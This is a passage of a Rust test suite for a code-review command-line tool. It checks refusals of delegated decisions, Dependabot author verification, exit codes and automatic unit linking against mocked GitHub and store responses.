        unavailable_get("review", &dkey),
    ]);
    let detail = refusal(&mut s, "start", &r, "store_refused", "apply");
    assert_eq!(detail, json!({"codes": ["duplicate_running_review"]}));

    // 7. Idempotent retry of the same request_id (already started & running): skips ask_question, returns already_applied.
    let mut replay = start_with_intent();
    replay.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "already_applied", "edits": [{"change": "initial", "id": id("review")}]},
    }))
    .unwrap();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), false, &["duplicate_running_review"]),
        get_of("review", &dkey, json!({"status": "running"})),
        replay,
        get("review", json!({"status": "running"})),
    ]);
    let (v, code) = execute(&mut s, "start", &r).unwrap();
    assert_eq!((code, v["outcome"].as_str()), (0, Some("already_applied")));
    s.finish();

    // 7b. Same idempotent retry with ONT_AGENT set uses that agent in the derived key.
    let agent = "custom-lead-agent";
    let agent_dkey = derived_start_key(agent);
    assert_ne!(agent_dkey, dkey);
    let mut replay = start_with_intent();
    replay.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "already_applied", "edits": [{"change": "initial", "id": id("review")}]},
    }))
    .unwrap();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), false, &["duplicate_running_review"]),
        get_of("review", &agent_dkey, json!({"status": "running"})),
        replay,
        get("review", json!({"status": "running"})),
    ]);
    s.env.push(("ONT_AGENT".into(), agent.into()));
    let (v, code) = execute(&mut s, "start", &r).unwrap();
    assert_eq!((code, v["outcome"].as_str()), (0, Some("already_applied")));
    s.finish();

    // 8. ask_question returning already_applied is treated as idempotent and proceeds to start_unit_review.
    let mut replayed_q = cap_question_apply(dec_key, intent_key, "owner/repo#12", 3);
    let q_key = format!("q-cap-{}", &hash(dec_key.as_bytes())[..32]);
    replayed_q.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "already_applied", "edits": [{"change": "initial", "id": id_of("question", &q_key)}]},
    }))
    .unwrap();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), true, &[]),
        replayed_q,
        start_with_intent(),
    ]);
    assert_eq!(execute(&mut s, "start", &r).unwrap().1, 0);
    s.finish();

    // 9. Concurrent race: validate passed, ask_question created, start_unit_review refused -> does NOT withdraw q-cap-*.
    let mut dup_apply = start_with_intent();
    dup_apply.success = false;
    dup_apply.bytes = serde_json::to_vec(&json!({
        "status": "refused",
        "code": "submission_criteria",
        "failed": ["duplicate_running_review"],
    }))
    .unwrap();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision),
        get_of("request", del_key, valid_delegation),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params, true, &[]),
        cap_question_apply(dec_key, intent_key, "owner/repo#12", 3),
        dup_apply,
    ]);
    let e = execute(&mut s, "start", &r).unwrap_err();
    assert_eq!((e.code, e.field.as_str()), ("store_refused", "apply"));
    assert_eq!(
        e.detail["codes"],
        json!(["duplicate_running_review", "submission_criteria"])
    );
    s.finish();
    assert!(
        !s.calls
            .iter()
            .any(|(p, _, b)| p == "ont" && b["action_type"] == "withdraw_question")
    );
}

// spec: specs/ap/review.md#R7
#[test]
fn r7_delegated_decision_refusals_apply_nothing() {
    let dec_key = "dec-cap-bad";
    let del_key = "rq-del-bad";
    let intent_key = "my-intent";
    let intent_id = id_of("intent", intent_key);

    let mut req = start_request();
    req["intent"] = intent_id.clone();
    req["again"] = json!(format!("{dec_key}: try again"));

    let base_dec = json!({
        "kind": "approval_with_reason",
        "basis": "review-cap owner/repo#12",
        "intent": intent_id,
        "at": "2026-11-14T09:00:00Z",
        "request": id_of("request", del_key),
    });
    let base_del = json!({
        "status": "current",
        "kind": "delegation",
        "words_verified": true,
        "route": "intent",
        "intent": intent_id,
    });
    let with = |obj: &Value, extra: Value| {
        let mut o = obj.clone();
        o.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        o
    };

    // Neither a request nor a decision -> unknown_request.
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        unavailable_get("decision", dec_key),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "unknown_request");

    // (1) Wrong kind -> not_a_delegated_decision (checked first, no extra reads).
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of(
            "decision",
            dec_key,
            with(&base_dec, json!({"kind": "departure", "basis": "wrong"})),
        ),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "not_a_delegated_decision", "wrong kind");

    // (5) Wrong basis -> not_a_delegated_decision (checked last, after 1..4 pass).
    for (dec, label) in [
        (
            with(&base_dec, json!({"basis": "review-cap owner/repo#99"})),
            "wrong pr",
        ),
        (with(&base_dec, json!({"basis": ""})), "empty basis"),
        (
            with(
                &base_dec,
                json!({"basis": "other\nreview-cap owner/repo#12"}),
            ),
            "not first line",
        ),
        (
            with(
                &base_dec,
                json!({"basis": "review-cap owner/repo#12 extra"}),
            ),
            "trailing text",
        ),
    ] {
        let mut s = Script::new(vec![
            search_reviews(three_repairs()),
            unavailable_get("request", dec_key),
            get_of("decision", dec_key, dec),
            get_of("request", del_key, base_del.clone()),
        ]);
        let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
        assert_eq!(detail["again"], "not_a_delegated_decision", "{label}");
    }

    // Strict check order 2 -> 3 -> 4 -> 5 on multi-failure decisions.
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of(
            "decision",
            dec_key,
            with(
                &base_dec,
                json!({"intent": id_of("intent", "other"), "at": "2026-11-14T07:00:00Z", "basis": "wrong"}),
            ),
        ),
    ]);
    assert_eq!(
        refusal(&mut s, "start", &req, "review_round_cap", "again")["again"],
        "not_routed_here",
        "check (2) before (3)/(5)"
    );
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of(
            "decision",
            dec_key,
            with(
                &base_dec,
                json!({"at": "2026-11-14T07:00:00Z", "basis": "wrong"}),
            ),
        ),
    ]);
    assert_eq!(
        refusal(&mut s, "start", &req, "review_round_cap", "again")["again"],
        "decided_before_the_newest_repair",
        "check (3) before (4)/(5)"
    );
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of(
            "decision",
            dec_key,
            with(&base_dec, json!({"basis": "wrong"})),
        ),
        get_of(
            "request",
            del_key,
            with(&base_del, json!({"status": "superseded"})),
        ),
    ]);
    assert_eq!(
        refusal(&mut s, "start", &req, "review_round_cap", "again")["again"],
        "delegation_not_current",
        "check (4) before (5)"
    );

    // Review with no intent cannot take the delegated path -> not_routed_here.
    let mut no_intent_req = req.clone();
    no_intent_req.as_object_mut().unwrap().remove("intent");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, base_dec.clone()),
    ]);
    let detail = refusal(&mut s, "start", &no_intent_req, "review_round_cap", "again");
    assert_eq!(detail["again"], "not_routed_here");

    // Decision intent mismatch -> not_routed_here.
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of(
            "decision",
            dec_key,
            with(&base_dec, json!({"intent": id_of("intent", "other")})),
        ),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "not_routed_here");

    // Decision wave missing or wrong intent -> not_routed_here.
    let mut wave_dec = base_dec.clone();
    wave_dec.as_object_mut().unwrap().remove("intent");
    wave_dec["wave"] = id_of("wave", "w-other");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, wave_dec.clone()),
        get_of(
            "wave",
            "w-other",
            json!({"intent": id_of("intent", "other")}),
        ),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "not_routed_here");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, wave_dec),
        unavailable_get("wave", "w-other"),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "not_routed_here");

    // decision.at <= newest repair closed_at -> decided_before_the_newest_repair.
    for at in ["2026-11-14T08:00:00Z", "2026-11-14T07:59:59Z"] {
        let mut s = Script::new(vec![
            search_reviews(three_repairs()),
            unavailable_get("request", dec_key),
            get_of("decision", dec_key, with(&base_dec, json!({"at": at}))),
        ]);
        let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
        assert_eq!(detail["again"], "decided_before_the_newest_repair", "{at}");
    }

    // decision.request absent or unavailable -> delegation_not_current.
    let mut no_req_dec = base_dec.clone();
    no_req_dec.as_object_mut().unwrap().remove("request");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, no_req_dec),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "delegation_not_current");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, base_dec.clone()),
        unavailable_get("request", del_key),
    ]);
    let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
    assert_eq!(detail["again"], "delegation_not_current");

    // decision.request not current / wrong kind / unverified -> delegation_not_current.
    for (del, label) in [
        (with(&base_del, json!({"status": "superseded"})), "status"),
        (with(&base_del, json!({"kind": "order"})), "kind"),
        (
            with(&base_del, json!({"words_verified": false})),
            "unverified",
        ),
    ] {
        let mut s = Script::new(vec![
            search_reviews(three_repairs()),
            unavailable_get("request", dec_key),
            get_of("decision", dec_key, base_dec.clone()),
            get_of("request", del_key, del),
        ]);
        let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
        assert_eq!(detail["again"], "delegation_not_current", "{label}");
    }

    // decision.request aside or routed elsewhere -> not_routed_here.
    for (del, label) in [
        (with(&base_del, json!({"route": "aside"})), "aside"),
        (
            with(
                &base_del,
                json!({"route": "intent", "intent": id_of("intent", "other")}),
            ),
            "other intent",
        ),
        (
            with(
                &base_del,
                json!({"route": "subject", "subject": id_of("intent", "other")}),
            ),
            "other subject",
        ),
    ] {
        let mut s = Script::new(vec![
            search_reviews(three_repairs()),
            unavailable_get("request", dec_key),
            get_of("decision", dec_key, base_dec.clone()),
            get_of("request", del_key, del),
        ]);
        let detail = refusal(&mut s, "start", &req, "review_round_cap", "again");
        assert_eq!(detail["again"], "not_routed_here", "{label}");
    }
}

// ---- Dependabot admission (specs/ap/review.md R9) ----------------------------------------------

/// The work root of one test: `<root>/work/example/prompt.md` holds the prompt of the request.
struct Work {
    root: PathBuf,
}
impl Work {
    fn new(tag: &str) -> Self {
        use std::sync::atomic::{AtomicU64, Ordering};
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let base = std::env::var_os("AP_S03_TEST_ROOT")
            .map(PathBuf::from)
            .unwrap_or_else(std::env::temp_dir);
        let root = base.join(format!(
            "review-dependabot-{tag}-{}-{}",
            std::process::id(),
            SEQ.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("work/example")).unwrap();
        std::fs::write(root.join("work/example/prompt.md"), "Review this head\n").unwrap();
        Self { root }
    }
    fn task(&self) -> String {
        self.root
            .join("work/example")
            .to_string_lossy()
            .into_owned()
    }
    fn prompt(&self) -> String {
        format!("{}/prompt.md", self.task())
    }
    fn changes(&self) -> String {
        format!("{}/dependency-changes.md", self.task())
    }
}
impl Drop for Work {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root);
    }
}
/// `Hybrid` with a work root of its own and no policy file.
struct DepSys {
    inner: Hybrid,
    root: PathBuf,
}
impl System for DepSys {
    fn call_env(
        &mut self,
        program: &str,
        argv: &[String],
        body: &Value,
        ms: u64,
        env: &[(&str, &str)],
    ) -> Answer {
        self.inner.call_env(program, argv, body, ms, env)
    }
    fn call(&mut self, program: &str, argv: &[String], body: &Value, ms: u64) -> Answer {
        self.inner.call(program, argv, body, ms)
    }
    fn work_root(&self) -> PathBuf {
        self.root.join("work")
    }
    fn policy_file(&self) -> Option<PathBuf> {
        None
    }
}
fn dep_commit(sha: &str) -> Value {
    json!({
        "sha": sha,
        "author": {"login": "dependabot[bot]", "id": 49_699_333, "type": "Bot"},
        "committer": {"login": "web-flow"},
        "commit": {"verification": {"verified": true}},
    })
}
fn dep_pr(head: &str, state: &str, cross: bool) -> Step {
    step(
        "gh",
        "pr view 12 --repo owner/repo --json state,baseRefName,headRefOid,isCrossRepository",
        Value::Null,
        json!({"state": state, "baseRefName": "main", "headRefOid": head, "isCrossRepository": cross}),
    )
}
fn dep_page(n: usize, commits: &[Value]) -> Step {
    step(
        "gh",
        &format!("api repos/owner/repo/pulls/12/commits?per_page=100&page={n}"),
        Value::Null,
        json!(commits),
    )
}
/// Pages of 100 commits of `commits`, the way `gh api` serves them.
fn dep_pages(commits: &[Value]) -> Vec<Step> {
    let mut pages: Vec<Step> = commits
        .chunks(100)
        .enumerate()
        .map(|(i, c)| dep_page(i + 1, c))
        .collect();
    if commits.len().is_multiple_of(100) {
        pages.push(dep_page(pages.len() + 1, &[]));
    }
    pages
}
const BASE_LOCK: &str = "version = 3\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.1\"\n\n[[package]]\nname = \"tokio\"\nversion = \"1.0.0\"\n";
const HEAD_LOCK: &str = "version = 3\n\n[[package]]\nname = \"newcrate\"\nversion = \"0.1.0\"\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.2\"\n\n[[package]]\nname = \"tokio\"\nversion = \"1.0.0\"\n";
/// A repository whose base holds a lock file, a manifest and a workflow, and whose pull request
/// branch bumps `serde` and the checkout action and adds `newcrate` and the cache action.
fn dependabot_repo(tag: &str) -> (TempRepo, String, String) {
    let repo = TempRepo::new(tag);
    repo.write("Cargo.lock", BASE_LOCK);
    repo.write(
        "Cargo.toml",
        "[package]\nname = \"x\"\nversion = \"0.1.0\"\n\n[dependencies]\nserde = \"1.0.1\"\ntokio = { version = \"1.0.0\", features = [\"rt\"] }\n",
    );
    repo.write(
        ".github/workflows/ci.yml",
        "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@1111 # v3\n",
    );
    repo.git(&["add", "."]);
    repo.git(&["commit", "--quiet", "-m", "dependencies"]);
    let base = repo.rev("HEAD");
    repo.set_origin("main", &base);
    repo.git(&["checkout", "--quiet", "-b", "dependabot/cargo/serde"]);
    repo.write("Cargo.lock", HEAD_LOCK);
    repo.write(
        "Cargo.toml",
        "[package]\nname = \"x\"\nversion = \"0.1.0\"\n\n[dependencies]\nnewcrate = \"0.1.0\"\nserde = \"1.0.2\"\ntokio = { version = \"1.0.0\", features = [\"rt\"] }\n",
    );
    repo.write(
        ".github/workflows/ci.yml",
        "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@2222 # v4\n      - uses: actions/cache@3333 # v4\n",
    );
    repo.git(&["add", "."]);
    repo.git(&["commit", "--quiet", "-m", "Bump serde"]);
    let head = repo.rev("HEAD");
    (repo, base, head)
}
fn dep_request(work: &Work, repo: &TempRepo, head: &str) -> Value {
    json!({
        "task_dir": work.task(),
        "kind": "packet",
        "head": head,
        "repository": "owner/repo",
        "pull_request": 12,
        "model": "opus",
        "effort": "high",
        "prompt": work.prompt(),
        "worktree": repo.path_str(),
        "author_family": "dependabot",
    })
}
fn dep_sys(work: &Work, steps: Vec<Step>) -> DepSys {
    DepSys {
        inner: Hybrid::new(steps),
        root: work.root.clone(),
    }
}
/// The expected `dependency-changes.md` of `dependabot_repo`.
fn dep_expected(base: &str, head: &str) -> String {
    format!(
        "# Dependency changes\n\nbase: {base}\nhead: {head}\n\n## .github/workflows/ci.yml\n\n- actions/cache: (none) -> 3333 # v4 NEW\n- actions/checkout: 1111 # v3 -> 2222 # v4\n\n## Cargo.lock\n\n- newcrate: (none) -> 0.1.0 NEW\n- serde: 1.0.1 -> 1.0.2\n\n## Cargo.toml\n\n- newcrate: (none) -> 0.1.0 NEW\n- serde: 1.0.1 -> 1.0.2\n"
    )
}
fn dep_apply(work: &Work, head: &str, prompt: &str) -> Step {
    let sha = hash(prompt.as_bytes());
    apply(
        "start_unit_review",
        format!(
            "rv-start-{}",
            &hash(format!("example\npacket\n{head}\n{sha}").as_bytes())[..40]
        ),
        json!({"kind":"packet","head":head,"model":"opus","family":"anthropic","effort":"high","prompt":work.prompt(),"prompt_sha256":sha,"author_family":"dependabot","repository":"owner/repo","pull_request":12}),
    )
}

// spec: specs/ap/review.md#R9
#[test]
fn r9_a_dependabot_head_starts_with_dependency_changes_in_its_packet() {
    let (repo, base, head) = dependabot_repo("ok");
    let work = Work::new("ok");
    let expected = dep_expected(&base, &head);
    let packet = format!(
        "Review this head\n\n## Dependency changes\n\nPath: {}\nSHA-256: {}\n",
        work.changes(),
        hash(expected.as_bytes())
    );
    let mut steps = vec![dep_pr(&head, "OPEN", false)];
    steps.extend(dep_pages(&[dep_commit(&"1".repeat(40)), dep_commit(&head)]));
    steps.extend([
        search_reviews(vec![]),
        pr(&head, "OPEN", "main"),
        dep_apply(&work, &head, &packet),
    ]);
    let mut s = dep_sys(&work, steps);
    let (v, code) = execute(&mut s, "start", &dep_request(&work, &repo, &head)).unwrap();
    assert_eq!(code, 0, "{v}");
    s.inner.finish();
    assert_eq!(std::fs::read_to_string(work.changes()).unwrap(), expected);
    assert_eq!(std::fs::read_to_string(work.prompt()).unwrap(), packet);
    assert_eq!(v["prompt_sha256"], hash(packet.as_bytes()));
    assert_eq!(
        v["dependency_changes"],
        json!({"path": work.changes(), "sha256": hash(expected.as_bytes())})
    );

    // A second start of the same head and prompt writes the same bytes and the same request.
    let mut steps = vec![dep_pr(&head, "OPEN", false)];
    steps.extend(dep_pages(&[dep_commit(&head)]));
    steps.extend([
        search_reviews(vec![]),
        pr(&head, "OPEN", "main"),
        dep_apply(&work, &head, &packet),
    ]);
    let mut s = dep_sys(&work, steps);
    execute(&mut s, "start", &dep_request(&work, &repo, &head)).unwrap();
    s.inner.finish();
    assert_eq!(std::fs::read_to_string(work.changes()).unwrap(), expected);
    assert_eq!(std::fs::read_to_string(work.prompt()).unwrap(), packet);
}

// spec: specs/ap/review.md#R9
#[test]
fn r9_two_hundred_fifty_commits_are_read_and_a_head_without_changes_says_so() {
    let (repo, base, head) = dependabot_repo("many");
    let work = Work::new("many");
    let mut commits: Vec<Value> = (0..249).map(|i| dep_commit(&format!("{i:040}"))).collect();
    commits.push(dep_commit(&head));
    let expected = dep_expected(&base, &head);
    let packet = format!(
        "Review this head\n\n## Dependency changes\n\nPath: {}\nSHA-256: {}\n",
        work.changes(),
        hash(expected.as_bytes())
    );
    let mut steps = vec![dep_pr(&head, "OPEN", false)];
    steps.extend(dep_pages(&commits));
    assert_eq!(steps.len(), 1 + 3);
    steps.extend([
        search_reviews(vec![]),
        pr(&head, "OPEN", "main"),
        dep_apply(&work, &head, &packet),
    ]);
    let mut s = dep_sys(&work, steps);
    execute(&mut s, "start", &dep_request(&work, &repo, &head)).unwrap();
    s.inner.finish();

    // A head that changes no lock file, manifest or workflow: the file says no package changed.
    repo.write("note.txt", "x\n");
    repo.git(&["add", "."]);
    repo.git(&["commit", "--quiet", "-m", "note"]);
    let tip = repo.rev("HEAD");
    repo.git(&["checkout", "--quiet", "-b", "plain", &base]);
    repo.write("note.txt", "x\n");
    repo.git(&["add", "."]);
    repo.git(&["commit", "--quiet", "-m", "note"]);
    let plain = repo.rev("HEAD");
    assert_ne!(tip, plain);
    let work = Work::new("none");
    let mut steps = vec![dep_pr(&plain, "OPEN", false)];
    steps.extend(dep_pages(&[dep_commit(&plain)]));
    steps.extend([search_reviews(vec![]), pr(&plain, "OPEN", "main")]);
    let expected = format!(
        "# Dependency changes\n\nbase: {base}\nhead: {plain}\n\nNo package or action changed.\n"
    );
    let packet = format!(
        "Review this head\n\n## Dependency changes\n\nPath: {}\nSHA-256: {}\n",
        work.changes(),
        hash(expected.as_bytes())
    );
    steps.push(dep_apply(&work, &plain, &packet));
    let mut s = dep_sys(&work, steps);
    execute(&mut s, "start", &dep_request(&work, &repo, &plain)).unwrap();
    s.inner.finish();
    assert_eq!(std::fs::read_to_string(work.changes()).unwrap(), expected);
}

// spec: specs/ap/review.md#R9
#[test]
fn r9_every_other_head_is_refused_author_not_dependabot_and_nothing_is_written() {
    let (repo, _base, head) = dependabot_repo("refuse");
    let other = "2".repeat(40);
    let mutated = |edit: &dyn Fn(&mut Value)| {
        let mut c = dep_commit(&head);
        edit(&mut c);
        c
    };
    let two = |c: Value| vec![dep_commit(&other), c];
    let mut many: Vec<Value> = (0..250).map(|i| dep_commit(&format!("{i:040}"))).collect();
    many.push(dep_commit(&head));
    let failed = |n: usize| {
        let mut p = dep_page(n, &[dep_commit(&head)]);
        p.success = false;
        p
    };
    let cases: Vec<(&str, Vec<Step>)> = vec![
        ("fork", vec![dep_pr(&head, "OPEN", true)]),
        ("closed", vec![dep_pr(&head, "CLOSED", false)]),
        ("merged", vec![dep_pr(&head, "MERGED", false)]),
        ("failed commit read", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.push(failed(1));
            v
        }),
        ("failed second page", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.push(dep_page(1, &vec![dep_commit(&other); 100]));
            v.push(failed(2));
            v
        }),
        ("not a list", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.push(step(
                "gh",
                "api repos/owner/repo/pulls/12/commits?per_page=100&page=1",
                Value::Null,
                json!({"message": "Not Found"}),
            ));
            v
        }),
        ("no commit", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[]));
            v
        }),
        ("one commit by someone else", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&two(mutated(&|c| {
                c["author"] = json!({"login": "someone", "id": 1, "type": "User"});
            }))));
            v
        }),
        ("login is not the id", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[mutated(&|c| c["author"]["id"] = json!(1))]));
            v
        }),
        ("id of a user", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[mutated(&|c| {
                c["author"]["type"] = json!("User")
            })]));
            v
        }),
        ("committed by someone else", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[mutated(&|c| {
                c["committer"]["login"] = json!("octocat")
            })]));
            v
        }),
        ("not verified", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[mutated(&|c| {
                c["commit"]["verification"]["verified"] = json!(false);
            })]));
            v
        }),
        ("no account", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[mutated(&|c| c["author"] = Value::Null)]));
            v
        }),
        ("head is not the last commit", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&[dep_commit(&other)]));
            v
        }),
        ("more than 250 commits", {
            let mut v = vec![dep_pr(&head, "OPEN", false)];
            v.extend(dep_pages(&many).into_iter().take(3));
            v
        }),
    ];
    for (label, steps) in cases {
        let work = Work::new("refuse");
        let mut s = dep_sys(&work, steps);
        let e = execute(&mut s, "start", &dep_request(&work, &repo, &head)).unwrap_err();
        assert_eq!(
            (e.code, e.field.as_str()),
            ("author_not_dependabot", "author_family"),
            "{label}"
        );
        s.inner.finish();
        assert!(
            !s.inner
                .calls
                .iter()
                .any(|(p, a, _)| p == "ont" || a.starts_with(&["api".into(), "--method".into()])),
            "{label}"
        );
        assert!(!std::path::Path::new(&work.changes()).exists(), "{label}");
        assert_eq!(
            std::fs::read_to_string(work.prompt()).unwrap(),
            "Review this head\n",
            "{label}"
        );
    }

    // A request that names a unit, or no pull request, is refused before any call.
    let work = Work::new("unit");
    for edit in [json!({"unit": id("unit")}), json!({"pull_request": null})] {
        let mut r = dep_request(&work, &repo, &head);
        if edit.get("pull_request").is_some() {
            r.as_object_mut().unwrap().remove("pull_request");
        } else {
            r["unit"] = edit["unit"].clone();
        }
        let mut s = dep_sys(&work, vec![]);
        let e = execute(&mut s, "start", &r).unwrap_err();
        assert_eq!(
            (e.code, e.field.as_str()),
            ("author_not_dependabot", "author_family")
        );
        s.inner.finish();
        assert!(s.inner.calls.is_empty());
    }

    // The words of a request are read as before: the other families are unchanged.
    let mut s = Script::new(vec![]);
    let mut r = start_request();
    r["author_family"] = json!("dependabots");
    refusal(&mut s, "start", &r, "invalid_input", "author_family");
}

// spec: specs/ap/review.md#R9
#[test]
fn r9_the_refusal_exits_10_and_prints_its_error_on_standard_error() {
    use std::{
        io::Write,
        process::{Command, Stdio},
    };
    let mut child = Command::new(env!("CARGO_BIN_EXE_ap"))
        .args(["review", "start"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let request = json!({"task_dir": "/root/workspace/work/example", "kind": "packet", "head": HEAD, "model": "opus", "effort": "high", "prompt": PROMPT, "author_family": "dependabot"});
    child
        .stdin
        .take()
        .unwrap()
        .write_all(request.to_string().as_bytes())
        .unwrap();
    let out = child.wait_with_output().unwrap();
    assert_eq!(out.status.code(), Some(10));
    assert!(out.stdout.is_empty());
    let said: Value = serde_json::from_slice(&out.stderr).unwrap();
    assert_eq!(said["error"]["code"], "author_not_dependabot");
    assert_eq!(said["error"]["field"], "author_family");
}

// spec: specs/ap/review.md#R10
#[test]
fn r10_start_auto_links_unique_open_unit_by_branch() {
    fn pr_with_branch(head: &str, branch: &str, is_cross_repo: bool) -> Step {
        step(
            "gh",
            "pr view 12 --repo owner/repo --json state,baseRefName,headRefOid,headRefName,isCrossRepository",
            Value::Null,
            json!({
                "state": "OPEN",
                "baseRefName": "main",
                "headRefOid": head,
                "headRefName": branch,
                "isCrossRepository": is_cross_repo,
            }),
        )
    }
    fn search_units(units: Vec<Value>) -> Step {
        step(
            "ont",
            "search",
            json!({"object_type": "unit", "where": {"all": []}, "limit": 200}),
            json!({"status": "ok", "result": {"basis": {"qualified": true}, "objects": units, "continuation": null}}),
        )
    }
    fn obj_id(kind: &str, key: &str) -> Value {
        json!({
            "object_type": kind,
            "namespace": {"instance": "vps://palantirkc", "account": "root"},
            "native_key": key,
        })
    }
    fn unit_obj(key: &str, state: &str, branch: &str, repo: &str, intent: Option<&str>) -> Value {
        let mut fields = serde_json::Map::new();
        fields.insert("state".into(), json!({"kind": "value", "value": state}));
        fields.insert("branch".into(), json!({"kind": "value", "value": branch}));
        fields.insert("repository".into(), json!({"kind": "value", "value": repo}));
        if let Some(ik) = intent {
            fields.insert(
                "intent".into(),
                json!({"kind": "value", "value": obj_id("intent", ik)}),
            );
        }
        json!({
            "id": obj_id("unit", key),
            "head": {"fields": fields}
        })
    }

    let ph = hash(b"Review this head\n");
    let req_id = format!(
        "rv-start-{}",
        &hash(format!("example\npacket\n{HEAD}\n{ph}").as_bytes())[..40]
    );

    // 1. Unique active unit matching headRefName on a non-fork PR (ignoring dropped/merged/done) -> auto-links unit + intent.
    let expected_params = json!({
        "kind": "packet",
        "head": HEAD,
        "base": BASE,
        "repository": "owner/repo",
        "pull_request": 12,
        "model": "model",
        "effort": "high",
        "prompt": PROMPT,
        "prompt_sha256": ph,
        "unit": obj_id("unit", "u-active"),
        "intent": obj_id("intent", "int-1"),
    });
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/autolink", false),
        search_units(vec![
            unit_obj(
                "u-dropped",
                "dropped",
                "feat/autolink",
                "owner/repo",
                Some("int-old"),
            ),
            unit_obj(
                "u-merged",
                "merged",
                "feat/autolink",
                "owner/repo",
                Some("int-old"),
            ),
            unit_obj(
                "u-done",
                "done",
                "feat/autolink",
                "owner/repo",
                Some("int-old"),
            ),
            unit_obj(
                "u-other-repo",
                "running",
                "feat/autolink",
                "other/repo",
                Some("int-other"),
            ),
            unit_obj(
                "u-active",
                "running",
                "feat/autolink",
                "owner/repo",
                Some("int-1"),
            ),
        ]),
        apply("start_unit_review", req_id.clone(), expected_params.clone()),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 2. Ambiguous (two active units on same branch) -> leaves unit and intent omitted.
    let plain_params = json!({
        "kind": "packet",
        "head": HEAD,
        "base": BASE,
        "repository": "owner/repo",
        "pull_request": 12,
        "model": "model",
        "effort": "high",
        "prompt": PROMPT,
        "prompt_sha256": ph,
    });
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/ambiguous", false),
        search_units(vec![
            unit_obj(
                "u-1",
                "running",
                "feat/ambiguous",
                "owner/repo",
                Some("int-1"),
            ),
            unit_obj(
                "u-2",
                "accepted",
                "feat/ambiguous",
                "owner/repo",
                Some("int-2"),
            ),
        ]),
        apply("start_unit_review", req_id.clone(), plain_params.clone()),
